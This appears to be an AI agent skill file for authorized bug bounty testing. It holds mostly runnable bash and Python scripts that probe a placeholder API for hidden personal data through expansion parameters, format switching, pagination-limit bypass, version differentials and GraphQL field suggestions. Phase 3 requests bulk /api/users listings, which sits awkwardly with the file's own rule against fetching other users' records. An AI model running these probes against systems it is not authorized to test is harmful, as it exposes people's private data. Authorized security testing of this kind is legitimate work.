---
name: api-data-exposure
description: "Invoke this skill when the task is finding maximum PII exposure through API response manipulation techniques: field expansion parameters (?include=, ?expand=, ?fields=*), response format switching (JSON vs XML vs CSV reveals different fields), pagination limit bypass (?limit=99999 returns all records), undocumented include/embed parameters that pull in related user objects with PII, API version differential (v1 returns more than v2), and response filtering bypass where the server returns all fields but the client filters them. Bug bounty and authorized engagement use only."
---

# API Response Manipulation for Maximum PII Exposure

Under an **authorized** engagement, manipulate API request parameters to force endpoints to return more PII than they normally do — hidden fields, related user objects, and unfiltered data. Many APIs implement PII hiding at the client/presentation layer rather than the server layer, meaning the server always has the full data but normally only returns a subset. The goal is to find which parameter combination unlocks the full dataset. Prove with one confirming response from your own account.

## Boundaries

| Allowed | Prohibited |
|---|---|
| Testing parameter combinations on your own authenticated endpoints | Applying bulk data extraction techniques against endpoints containing real user records |
| Comparing API responses across different parameter combinations with your test account | Fetching other users' records even when the technique works |
| Documenting which parameter unlocks hidden PII fields | Using discovered techniques to extract real user datasets |

## Phase 1: Field expansion and selection parameters

```bash
SESSION="<your-session-cookie>"
TARGET="https://api.target.example.com"
BASE="/api/user/me"

# Test common field expansion parameters
EXPAND_PARAMS=(
    "?fields=*"
    "?fields=all"
    "?include=all"
    "?include=phone,email,address,id_card,dob,national_id"
    "?expand=profile,contact,identity,kyc,documents"
    "?embed=phone,email,address"
    "?select=*"
    "?attributes=all"
    "?with=contact,identity"
    "?full=true"
    "?detailed=true"
    "?verbose=true"
    "?raw=true"
    "?admin=true"
    "?internal=true"
    "?debug=true"
    "?v=full"
    "?format=full"
)

echo "Baseline response:"
BASELINE=$(curl -s "${TARGET}${BASE}" -H "Cookie: session=${SESSION}")
echo "$BASELINE" | jq 'keys'

for param in "${EXPAND_PARAMS[@]}"; do
    response=$(curl -s "${TARGET}${BASE}${param}" -H "Cookie: session=${SESSION}")
    
    # Compare field count with baseline
    base_keys=$(echo "$BASELINE" | python3 -c "import sys,json; d=json.load(sys.stdin); print(len(d))" 2>/dev/null)
    new_keys=$(echo "$response" | python3 -c "import sys,json; d=json.load(sys.stdin); print(len(d))" 2>/dev/null)
    
    if [ -n "$new_keys" ] && [ -n "$base_keys" ] && [ "$new_keys" -gt "$base_keys" ]; then
        echo "MORE FIELDS with ${param}: baseline=${base_keys} → expanded=${new_keys}"
        echo "$response" | jq 'keys'
    fi
done
```

## Phase 2: Response format switching

Different formats often expose different fields:

```bash
SESSION="<your-session-cookie>"
TARGET="https://api.target.example.com"
ENDPOINT="/api/user/me"

# Content-Type negotiation
for accept in \
    "application/json" \
    "application/xml" \
    "text/xml" \
    "text/csv" \
    "application/vnd.api+json" \
    "application/hal+json" \
    "application/ld+json"; do
    
    echo "=== Accept: $accept ==="
    curl -s "${TARGET}${ENDPOINT}" \
        -H "Cookie: session=${SESSION}" \
        -H "Accept: $accept" | head -50
    echo ""
done

# Format via query parameter
for fmt in json xml csv yaml txt; do
    echo "=== ?format=$fmt ==="
    curl -s "${TARGET}${ENDPOINT}?format=${fmt}" \
        -H "Cookie: session=${SESSION}" | head -50
done

# JSONP callback — sometimes returns unfiltered data
curl -s "${TARGET}${ENDPOINT}?callback=test&jsonp=test" \
    -H "Cookie: session=${SESSION}" | head -20
```

## Phase 3: Pagination limit bypass

```bash
SESSION="<your-session-cookie>"
TARGET="https://api.target.example.com"

# Test list endpoints with extreme limits
LIST_ENDPOINTS=(
    "/api/users"
    "/api/members"
    "/api/contacts"
    "/api/orders"
    "/api/transactions"
    "/api/notifications"
    "/api/search/users?q=a"
)

for endpoint in "${LIST_ENDPOINTS[@]}"; do
    echo "=== $endpoint ==="
    
    # Normal limit
    normal=$(curl -s "${TARGET}${endpoint}?page=1&limit=10" \
        -H "Cookie: session=${SESSION}" | python3 -c "import sys,json; d=json.load(sys.stdin); print(len(d) if isinstance(d,list) else len(d.get('data',d.get('items',d.get('results',[])))))" 2>/dev/null)
    
    # Bypass attempts
    for limit_param in \
        "limit=99999" "limit=-1" "limit=0" \
        "per_page=99999" "pageSize=99999" "count=99999" \
        "size=99999" "max=99999" "take=99999" "top=99999"; do
        
        response=$(curl -s "${TARGET}${endpoint}?${limit_param}" \
            -H "Cookie: session=${SESSION}")
        count=$(echo "$response" | python3 -c "import sys,json; d=json.load(sys.stdin); print(len(d) if isinstance(d,list) else len(d.get('data',d.get('items',d.get('results',[])))))" 2>/dev/null)
        
        if [ -n "$count" ] && [ -n "$normal" ] && [ "$count" -gt "$normal" ]; then
            echo "LIMIT BYPASS: ${limit_param} returned $count records (normal: $normal)"
            # Check if records contain PII
            echo "$response" | python3 -c "
import sys, json
d = json.load(sys.stdin)
items = d if isinstance(d,list) else d.get('data',d.get('items',d.get('results',[])))
if items:
    print('Sample record fields:', list(items[0].keys()) if isinstance(items[0],dict) else 'not dict')
" 2>/dev/null
        fi
    done
done
```

## Phase 4: Related resource embedding (include/expand chains)

```bash
SESSION="<your-session-cookie>"
TARGET="https://api.target.example.com"

# Many REST APIs support embedding related resources
# e.g., GET /api/orders?include=buyer,seller,recipient

# Discover what can be expanded by reading error messages
curl -s "${TARGET}/api/orders?include=invalid_field" \
    -H "Cookie: session=${SESSION}" | jq .
# Error: "Invalid include: invalid_field. Valid includes: buyer, seller, address, payment"
# → reveals valid expansion targets

# Test all discovered expand values
EXPANDABLE=("user" "buyer" "seller" "recipient" "owner" "author" "creator" \
            "profile" "contact" "address" "identity" "kyc" "payment" "card" \
            "phone" "email" "document" "attachment" "metadata")

for resource in "${EXPANDABLE[@]}"; do
    result=$(curl -s "${TARGET}/api/orders?include=${resource}" \
        -H "Cookie: session=${SESSION}" | jq ".[0].${resource} // .[0].data[0].${resource}" 2>/dev/null)
    
    if [ "$result" != "null" ] && [ -n "$result" ]; then
        echo "EXPANDABLE: include=${resource} → $(echo $result | jq 'keys' 2>/dev/null)"
    fi
done

# Nested expansion: include=buyer.contact,buyer.address
curl -s "${TARGET}/api/orders?include=buyer.contact,buyer.address,buyer.identity" \
    -H "Cookie: session=${SESSION}" | jq '.[0].buyer'
```

## Phase 5: API version differential

```bash
SESSION="<your-session-cookie>"
TARGET="https://api.target.example.com"
ENDPOINT="/user/me"

# Test all API versions
VERSIONS=("v0" "v1" "v2" "v3" "v4" "v1.0" "v1.1" "v2.0" "beta" "alpha" "legacy" "old" "stable" "internal")

BASELINE=$(curl -s "${TARGET}/api/${VERSIONS[1]}${ENDPOINT}" -H "Cookie: session=${SESSION}" | jq 'keys' 2>/dev/null)
echo "Baseline (v1): $BASELINE"

for version in "${VERSIONS[@]}"; do
    for base_path in "/api/${version}" "/${version}" "/api-${version}" "/api.${version}"; do
        response=$(curl -s "${TARGET}${base_path}${ENDPOINT}" \
            -H "Cookie: session=${SESSION}" --max-time 5)
        
        new_keys=$(echo "$response" | jq 'keys' 2>/dev/null)
        
        if [ -n "$new_keys" ] && [ "$new_keys" != "$BASELINE" ]; then
            echo "VERSION DIFF: ${base_path}${ENDPOINT}"
            echo "Keys: $new_keys"
            # Check for PII fields
            echo "$response" | jq '{phone,email,phone_number,mobile,address,id_card,national_id,dob,name}' 2>/dev/null
        fi
    done
done
```

## Phase 6: Filtering bypass — server returns all, client filters

```bash
SESSION="<your-session-cookie>"
TARGET="https://api.target.example.com"

# Some APIs have frontend JS that hides fields — the API actually returns everything
# Bypass by calling the API directly and looking for hidden fields

python3 - << 'PYEOF'
import subprocess, json

SESSION = "<your-session-cookie>"
TARGET = "https://api.target.example.com"

ENDPOINTS = [
    "/api/user/me",
    "/api/profile",
    "/api/account",
    "/api/settings",
]

# PII fields that the UI might mask but API returns
SENSITIVE_FIELDS = [
    "phone", "phone_number", "mobile", "mobile_number", "telephone", "tel",
    "email", "email_address",
    "id_card", "id_number", "national_id", "id_card_number", "identity_number",
    "passport", "passport_number",
    "address", "home_address", "street_address", "full_address",
    "dob", "date_of_birth", "birthday", "birth_date",
    "ssn", "social_security",
    "bank_account", "bank_number", "card_number",
    "gender", "real_name", "full_name",
    "ip_address", "last_ip", "device_id",
    "internal_id", "admin_note", "risk_score",
]

for endpoint in ENDPOINTS:
    result = subprocess.run(
        ["curl", "-s", f"{TARGET}{endpoint}", "-H", f"Cookie: session={SESSION}"],
        capture_output=True, text=True, timeout=10
    )
    try:
        data = json.loads(result.stdout)
        # Flatten nested JSON
        def flatten(obj, prefix=""):
            items = {}
            if isinstance(obj, dict):
                for k, v in obj.items():
                    new_key = f"{prefix}.{k}" if prefix else k
                    items.update(flatten(v, new_key))
            else:
                items[prefix] = obj
            return items
        
        flat = flatten(data)
        found = {k: v for k, v in flat.items() 
                 if any(sf in k.lower() for sf in SENSITIVE_FIELDS)
                 and v not in [None, "", 0, False]}
        
        if found:
            print(f"\n=== {endpoint} ===")
            for k, v in found.items():
                val = str(v)
                masked = val[:3] + "***" + val[-2:] if len(val) > 6 else val[:2] + "***"
                print(f"  {k}: {masked}")
    except:
        pass
PYEOF
```

## Phase 7: GraphQL field suggestion exploitation

```bash
SESSION="<your-session-cookie>"
TARGET="https://api.target.example.com/graphql"

# Query with wrong field names to trigger suggestions
# GraphQL error messages often reveal valid field names
python3 - << 'PYEOF'
import subprocess, json, re

SESSION = "<your-session-cookie>"
TARGET = "https://api.target.example.com/graphql"

# Try wrong field names that sound like PII fields
PROBE_FIELDS = [
    "phone_num", "phoneNumber", "phone_no",
    "email_addr", "emailAddress",
    "id_card_num", "idCardNumber", "national_id_num",
    "passport_num", "passportNumber",
    "home_addr", "homeAddress", "street_addr",
    "birth_date", "dob_date", "birthday_date",
    "bank_acc", "bankAccount", "card_num",
    "real_nam", "fullNam", "given_nam",
]

for field in PROBE_FIELDS:
    result = subprocess.run(
        ["curl", "-s", TARGET,
         "-H", f"Cookie: session={SESSION}",
         "-H", "Content-Type: application/json",
         "-d", json.dumps({"query": f"{{ me {{ {field} }} }}"})],
        capture_output=True, text=True, timeout=10
    )
    try:
        response = json.loads(result.stdout)
        for error in response.get("errors", []):
            msg = error.get("message", "")
            # Look for "Did you mean X?" in suggestions
            suggestions = re.findall(r'Did you mean "([^"]+)"', msg)
            if suggestions:
                print(f"Field suggestion for '{field}': {suggestions}")
    except:
        pass
PYEOF
```

## Phase 8: Arjun — automated hidden parameter discovery

```bash
TARGET="https://target.example.com"
SESSION="<your-session-cookie>"

# arjun discovers hidden GET/POST parameters the API accepts
# Tests thousands of parameter names and detects by response difference

# Scan user endpoint for hidden params
arjun -u "${TARGET}/api/user/me" \
    --headers "Cookie: session=${SESSION}" \
    -m GET \
    --stable \
    -t 5 2>/dev/null

# Scan with POST body
arjun -u "${TARGET}/api/users" \
    --headers "Cookie: session=${SESSION}" \
    -m POST \
    -T 5 2>/dev/null

# Focus on PII expansion params (custom wordlist)
cat > /tmp/pii_params.txt << 'EOF'
fields
include
expand
embed
select
attributes
with
full
detailed
verbose
raw
admin
internal
debug
v
format
all
extra
extended
hidden
private
sensitive
EOF

arjun -u "${TARGET}/api/user/me" \
    --headers "Cookie: session=${SESSION}" \
    -m GET \
    -w /tmp/pii_params.txt 2>/dev/null
```

## Tools

| Tool | Use | Notes |
|------|-----|-------|
| curl + jq | Parameter testing and response comparison | Always available |
| arjun | Automated hidden parameter discovery | Available after rebuild |
| python3 | JSON flattening, field analysis, differential comparison | Always available |
| ffuf | Fuzzing expand/include parameter values | Available in image |
| nuclei | API exposure templates | `nuclei -t exposures/apis/` |

## Completion self-check

- [ ] Field expansion parameters (?fields=*, ?include=all, ?expand=) were tested on all user endpoints.
- [ ] Response format switching (JSON/XML/CSV) was tested and responses compared.
- [ ] Pagination limit bypass was tested on all list endpoints.
- [ ] Related resource embedding was tested; error messages were used to discover valid expand values.
- [ ] All API versions (v0, v1, v2, beta, legacy) were compared for field differences.
- [ ] API responses were compared against UI rendering to find server-side hidden fields.
- [ ] GraphQL field suggestions were used to discover PII field names when introspection is disabled.
- [ ] Any endpoint returning more PII than the UI shows is recorded as a finding.
